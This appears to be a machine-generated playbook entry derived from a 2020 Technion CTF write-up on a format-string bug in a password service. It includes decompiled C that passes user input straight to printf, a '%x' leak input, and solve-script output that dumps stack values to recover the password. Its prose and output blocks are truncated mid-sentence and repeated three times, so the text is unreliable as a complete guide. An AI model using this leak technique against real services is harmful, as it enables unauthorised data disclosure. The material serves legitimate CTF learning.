# Secure Service

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0DF89A9D8589196E`
> Repository: Dvd848/CTFs
> Original path: 2020_Technion/Secure_Service.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/Secure_Service.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** 2020 Technion
**Difficulty:** 

## Description

The department of EEvil created a service to spread flags and ruin the competition, the service requires a passcode in order to receive the flag, see if you can get the passcode. A binary file was attached, as well as server details.

## Concept

The department of EEvil created a service to spread flags and ruin the competition, the service requires a passcode in order to receive the flag, see if you can get the passcode. A binary file was attached, as well as server details.

## Objective

Reproduce the documented solution for Secure Service and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

netcat, python, pwntools, file, ghidra

## Phases

### exploitation: Solution

Let's run the attached binary: The program asks us for a name and password. We probably need to provide the correct combination to get the flag. Let's open the program in Ghidra: We can see a few things here: If we get the password right, we will indeed get the flag (however the local binary provided to us has the flag redacted) The expected password is saved on the stack (in the local binary it's '##############') Most importantly: The name we provide to the program is passed as-is to printf, c

```bash
root@kali:/media/sf_CTFs/technion/Secure_Service# ./secure_service
Welcome to the EEvil departement secure service
Please enter you name: Fake
Hello Fake, Please enter the passcode: Password1
This is not the code! Are you trying to hack us?
```

**Expected:** root@kali:/media/sf_CTFs/technion/Secure_Service# python3 solve.py LOCAL
[*] '/media/sf_CTFs/technion/Secure_Service/secure_service'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] Index: 01, Value: 0x00007ffc86fbcb60, as ASCII: b'`\xcb\xfb\x86\xfc\x7f\x00\x00'
[*] Index: 02, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 03, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 04, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 05, Value: 0x0000000000000006, as ASCII: b'\x06\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 06, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 07, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 08, Value: 0x2323232323232323, as ASCII: b'########'
[*] Index: 09, Value: 0x0000232323232323, as ASCII: b'###
...
root@kali:/media/sf_CTFs/technion/Secure_Service# python3 solve.py
[*] '/media/sf_CTFs/technion/Secure_Service/secure_service'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:

### exploitation: Solution (command 2)

Let's run the attached binary: The program asks us for a name and password. We probably need to provide the correct combination to get the flag. Let's open the program in Ghidra: We can see a few things here: If we get the password right, we will indeed get the flag (however the local binary provided to us has the flag redacted) The expected password is saved on the stack (in the local binary it's '##############') Most importantly: The name we provide to the program is passed as-is to printf, c

```c
undefined8 main(void)

{
  int iVar1;
  long lVar2;
  char *local_RDI_43;
  long in_FS_OFFSET;
  char user_password [16];
  char real_password [16];
  char user_name [104];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  lVar2 = 0xc;
  local_RDI_43 = user_name;
  while (lVar2 != 0) {
    lVar2 = lVar2 + -1;
    *(undefined8 *)local_RDI_43 = 0;
    local_RDI_43 = local_RDI_43 + 8;
  }
  *(undefined4 *)local_RDI_43 = 0;
  user_password._0_8_ = 0;
  user_password._8_8_ = 0;
  real_password._0_8_ = 0x2323232323232323;
  real_password._8_8_ = 0x232323232323;
  puts("Welcome to the EEvil departement secure service");
  printf("Please enter you name: ");
  __isoc99_scanf("%100s",user_name);
  printf("Hello ");
  printf(user_name);
  printf(", Please enter the passcode: ");
  __isoc99_scanf(&DAT_00100b0b,user_password);
  iVar1 = strcmp(real_password,user_password);
  if (iVar1 == 0) {
    puts("Great, here is the flag: ################\nLong Live the EEmpire!");
  }
  else {
    puts("This is not the code! Are you trying to hack us?");
  }
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return 1;
}
```

**Expected:** root@kali:/media/sf_CTFs/technion/Secure_Service# python3 solve.py LOCAL
[*] '/media/sf_CTFs/technion/Secure_Service/secure_service'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] Index: 01, Value: 0x00007ffc86fbcb60, as ASCII: b'`\xcb\xfb\x86\xfc\x7f\x00\x00'
[*] Index: 02, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 03, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 04, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 05, Value: 0x0000000000000006, as ASCII: b'\x06\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 06, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 07, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 08, Value: 0x2323232323232323, as ASCII: b'########'
[*] Index: 09, Value: 0x0000232323232323, as ASCII: b'###
...
root@kali:/media/sf_CTFs/technion/Secure_Service# python3 solve.py
[*] '/media/sf_CTFs/technion/Secure_Service/secure_service'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:

### exploitation: Solution (command 3)

Let's run the attached binary: The program asks us for a name and password. We probably need to provide the correct combination to get the flag. Let's open the program in Ghidra: We can see a few things here: If we get the password right, we will indeed get the flag (however the local binary provided to us has the flag redacted) The expected password is saved on the stack (in the local binary it's '##############') Most importantly: The name we provide to the program is passed as-is to printf, c

```bash
root@kali:/media/sf_CTFs/technion/Secure_Service# ./secure_service
Welcome to the EEvil departement secure service
Please enter you name: %x
Hello 6f0a5b50, Please enter the passcode:
```

**Expected:** root@kali:/media/sf_CTFs/technion/Secure_Service# python3 solve.py LOCAL
[*] '/media/sf_CTFs/technion/Secure_Service/secure_service'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] Index: 01, Value: 0x00007ffc86fbcb60, as ASCII: b'`\xcb\xfb\x86\xfc\x7f\x00\x00'
[*] Index: 02, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 03, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 04, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 05, Value: 0x0000000000000006, as ASCII: b'\x06\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 06, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 07, Value: 0x0000000000000000, as ASCII: b'\x00\x00\x00\x00\x00\x00\x00\x00'
[*] Index: 08, Value: 0x2323232323232323, as ASCII: b'########'
[*] Index: 09, Value: 0x0000232323232323, as ASCII: b'###
...
root@kali:/media/sf_CTFs/technion/Secure_Service# python3 solve.py
[*] '/media/sf_CTFs/technion/Secure_Service/secure_service'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:

## Source

- Repository: `Dvd848/CTFs`
- Path: `2020_Technion/Secure_Service.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2020_Technion/Secure_Service.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
